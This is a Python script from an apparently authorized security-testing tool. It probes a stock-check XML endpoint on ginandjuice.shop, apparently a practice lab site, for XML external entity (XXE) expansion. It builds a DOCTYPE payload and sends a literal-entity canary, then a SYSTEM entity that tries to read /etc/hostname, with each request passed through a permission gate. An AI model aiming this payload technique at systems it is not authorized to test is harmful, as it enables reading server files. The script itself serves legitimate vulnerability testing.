"""In-band XXE probe: does this XML endpoint expand a DOCTYPE entity at all?

Two requests, both behind the mutation gate, both aimed at a harmless target
(`/etc/hostname`): the first proves whether entities are expanded at all by
using a literal value, the second replaces the literal with a SYSTEM entity.
If the canary comes back but the file does not, the endpoint expands entities
and blocks external ones; if neither comes back, the slot is not parsed as XML
and no file read is possible there without out-of-band infrastructure.

    UDJAT_MUTATION_POLICY=allow UDJAT_MUTATION_SCOPE=ginandjuice.shop \
    UDJAT_MUTATION_LOG=labs/real-world/mutations-round12.jsonl \
    python labs/real-world/probe_xxe_round12.py
"""
from __future__ import annotations

import json
import sys
import urllib.error
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))
from app import mutation  # noqa: E402

UA = "Udjat/1.2 (authorized verifier; two gated requests)"
URL = "https://ginandjuice.shop/catalog/product/stock"
CANARY = "UDJATXXECANARY4815"


def payload(value_xml: str) -> bytes:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        f'<!DOCTYPE stockCheck [<!ENTITY udjat {value_xml}>]>\n'
        "<stockCheck><productId>&udjat;</productId></stockCheck>\n"
    ).encode()


def send(body: bytes, reason: str) -> tuple[int | None, str]:
    if not mutation.permit("POST", URL, body, reason):
        raise SystemExit("refused by the mutation gate")
    req = urllib.request.Request(
        URL, data=body, method="POST",
        headers={"Content-Type": "application/xml", "User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=25) as resp:
            return resp.status, resp.read(4000).decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read(4000).decode("utf-8", "replace")


report = {}
status, body = send(payload(f'"{CANARY}"'),
                    "XXE diagnostic: literal DOCTYPE entity, no file access")
report["literal"] = {"status": status, "body": body[:300],
                     "expanded": CANARY in body}
print(json.dumps(report["literal"], indent=2))

status, body = send(payload('SYSTEM "file:///etc/hostname"'),
                    "XXE: read /etc/hostname through a SYSTEM entity (harmless file)")
report["file"] = {"status": status, "body": body[:300],
                  "leaked": any(len(line.strip()) > 3 and " " not in line.strip()
                                for line in body.splitlines() if "stock" not in line.lower())}
print(json.dumps(report["file"], indent=2))

Path("labs/real-world/gj-r12/xxe-report.json").write_text(
    json.dumps(report, indent=2), encoding="utf-8")
